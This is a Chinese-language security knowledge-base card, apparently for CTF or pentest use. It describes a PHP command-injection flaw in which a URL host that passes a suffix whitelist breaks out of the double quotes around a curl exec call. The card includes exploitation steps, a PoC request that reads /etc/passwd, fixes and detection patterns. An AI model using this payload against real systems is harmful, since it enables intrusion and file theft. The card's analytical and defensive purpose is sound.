---
id: web-php-rce-url-host-suffix-quote-curl-command-injection
title: 域名后缀白名单 + exec('curl "'.$host.'"')：任意 scheme://"|命令;"目标域 让 host 以白名单域结尾并闭合双引号注入命令
type: scenario
domain: web
path: web/php/rce
technique: php-host-suffix-whitelist-quote-breakout-curl-command-injection
tags:
- php
- command-injection
- curl
- url-validation
- quote-breakout
- whitelist-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:54:50+08:00'
  notes: 已对照原文与图片核对 host 后缀正则与 exec curl 双引号闭合；命令注入未实测
url: /docs/web/php/rce/web-php-rce-url-host-suffix-quote-curl-command-injection/
draft: false
kb_aliases:
- curl 双引号闭合命令注入
- host 后缀校验绕过
- FILTER_VALIDATE_URL 命令注入
- 任意协议 scheme 绕过
---

## 一句话结论

代码用 `filter_var($url, FILTER_VALIDATE_URL)` 校验 URL，再用 `preg_match('/allowed\.com$/', parse_url($url)['host'])` 要求 host 以白名单域结尾，然后执行 `exec('curl "'.$host.'"')`。由于 `FILTER_VALIDATE_URL` 接受任意 scheme，构造 `任意scheme://"|命令;"allowed.com` 可让 host 字符串以 `allowed.com` 结尾满足正则，同时其中的 `"` 闭合了 shell 双引号、`|` 把命令接进管道，命令被执行。

## 原理

- `FILTER_VALIDATE_URL` 只看语法，`x://...` 这种从未见过的 scheme 也返回合法；`parse_url` 会把 `"`、`|`、`;` 等字符保留在 host 部分（PHP 5/7 的 parse_url 对 host 字符约束宽松）。
- 后缀校验 `preg_match('/allowed\.com$/', $host)` 只锚定结尾，host 前半段完全自由，攻击者可以把 shell 元字符放进 host。
- 拼接方式 `exec('curl "'.$host.'"')` 在 host 前置一个未转义的双引号：payload 里的 `"` 与之配对提前关闭引用，`|` 开启管道，`;` 分隔后续命令，末尾的 `;allowed.com` 使 host 仍以白名单域结尾。
- 等价条件：任何「取 URL 的 host/路径拼进 shell 命令」且只做后缀或子串白名单的代码，都可能被同样的引号闭合手法击穿。

## 触发条件

- 用户可控 URL 的 host（或 path）进入 shell 命令拼接，拼接处残留未转义的双引号/单引号。
- 校验只做 host 后缀匹配、域名黑名单或 `FILTER_VALIDATE_URL` 语法校验，未对字符做 shell 转义。
- 服务器安装了 curl，执行用户有对应命令权限。

## 利用步骤

1. 观察 URL 校验逻辑：确认 `FILTER_VALIDATE_URL` 放行自定义 scheme、host 后缀匹配可满足。
2. 构造 payload：`scheme://"|<命令>;"allowed.com`，命令中避免使用会被 URL 解析吃掉的字符（空格可用 `<` 重定向技巧或 `$IFS`）。
3. 提交 `?url=<payload>`，命令输出随 `exec` 结果回显（如 `ls`、`cat flag`）。
4. 需要读取任意文件时用 `cat<文件名` 代替空格分隔。

## PoC

```http
GET /index.php?url=x://"|cat</etc/passwd;"allowed.com HTTP/1.1
Host: target
```

服务端执行等价于：

```sh
curl ""|cat</etc/passwd;"allowed.com"
```

`curl ""` 空参数失败后，管道右侧 `cat</etc/passwd` 执行，结果写入 `$result` 并回显。

## 变体与关联

- 变体：host 里放反引号、`$()`（若拼接在 `exec` 单参数字符串中且未转义）；命令中含 `/` 时 URL 仍合法，可直接写路径。
- 关联：路径前缀白名单 + 分号拼接、`-f` 参数注入等命令注入卡；核心都是「校验语义与 shell 语义不一致」。
- 修复：用 `escapeshellarg($host)`/`proc_open` 数组参数，禁止把 URL 片段拼进命令；协议白名单 + host 严格白名单。

## 检测与防御

- 检测：`url` 参数中出现自定义 scheme、引号、`|`、`;`、`<` 等字符；`exec/system` 调用 curl 且参数含用户输入。
- 防御：命令参数使用 `escapeshellarg`、尽量用 PHP curl 扩展代替 shell；URL 校验改用 scheme + host 双重白名单（严格相等或后缀匹配前先规范化）。
